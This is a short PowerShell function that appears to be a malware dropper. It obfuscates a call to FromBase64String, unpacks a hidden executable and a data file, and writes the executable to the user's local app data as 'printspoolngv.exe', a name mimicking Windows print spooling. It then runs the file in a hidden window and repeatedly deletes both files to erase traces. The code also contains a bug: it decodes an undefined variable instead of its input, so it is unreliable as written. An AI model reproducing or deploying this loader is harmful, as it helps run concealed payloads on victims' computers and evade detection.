function Extract-Container([byte[]]$bb) {
$p = Join-Path $env:LOCALAPPDATA 'printspoolngv.exe'
$q = [IO.Path]::ChangeExtension($p, 'db')
$t1 = 'Fro'; $t2 = 'mBa'; $t3 = 'se64Str' + 'ing'; $mn = $t1 + $t2 + $t3
$mi = [System.Convert].GetMethod($mn, [Type[]]@([string]))
$bb = $mi.Invoke($null, @($e)); $e = $null
$n = $bb[0] + ($bb[1] * 256) + ($bb[2] * 65536) + ($bb[3] * 16777216)
$ex = New-Object byte[] $n; [Array]::Copy($bb, 4, $ex, 0, $n)
$dn = $bb.Length - 4 - $n
$db = New-Object byte[] $dn; [Array]::Copy($bb, 4 + $n, $db, 0, $dn)
[IO.File]::WriteAllBytes($p, $ex)
[IO.File]::WriteAllBytes($q, $db)
Start-Sleep -Milliseconds 200
$proc = Start-Process -FilePath $p -WindowStyle Hidden -PassThru
$proc.WaitForExit(60000)
for ($i=0; $i -lt 10; $i++) {
  Remove-Item -LiteralPath $p,$q -Force -ErrorAction SilentlyContinue
}
}
